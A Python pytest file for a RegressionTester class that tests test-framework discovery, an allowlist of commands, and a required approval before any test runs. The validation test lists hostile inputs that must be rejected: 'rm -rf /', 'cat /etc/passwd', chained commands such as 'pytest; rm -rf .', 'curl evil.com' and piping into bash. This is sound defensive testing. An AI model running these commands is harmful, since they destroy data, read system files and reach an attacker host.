import os
import tempfile
import pytest
from app.debugger.regression_tester import RegressionTester, CommandSecurityViolationError


def test_test_suite_discovery():
    with tempfile.TemporaryDirectory() as tmp_dir:
        # Create Maven pom.xml
        with open(os.path.join(tmp_dir, "pom.xml"), "w") as f:
            f.write("<project></project>")

        discovered = RegressionTester.discover_tests(tmp_dir)
        frameworks = [d["framework"] for d in discovered]
        assert "maven" in frameworks
        assert discovered[0]["recommended_command"] == "mvn test"


def test_command_whitelist_validation():
    # Valid commands
    tokens = RegressionTester.validate_command("pytest")
    assert tokens == ["pytest"]

    tokens = RegressionTester.validate_command("mvn test")
    assert tokens == ["mvn", "test"]

    tokens = RegressionTester.validate_command("npm test")
    assert tokens == ["npm", "test"]

    # Disallowed commands
    with pytest.raises(CommandSecurityViolationError):
        RegressionTester.validate_command("rm -rf /")

    with pytest.raises(CommandSecurityViolationError):
        RegressionTester.validate_command("cat /etc/passwd")

    with pytest.raises(CommandSecurityViolationError):
        RegressionTester.validate_command("pytest; rm -rf .")

    with pytest.raises(CommandSecurityViolationError):
        RegressionTester.validate_command("mvn test && curl evil.com")

    with pytest.raises(CommandSecurityViolationError):
        RegressionTester.validate_command("npm test | bash")


def test_unapproved_test_execution_rejected():
    with tempfile.TemporaryDirectory() as tmp_dir:
        result = RegressionTester.execute_test(
            project_root=tmp_dir,
            command_str="pytest",
            approved=False,
        )
        assert result["status"] == "REJECTED"
        assert "approval is required" in result["error_output"]
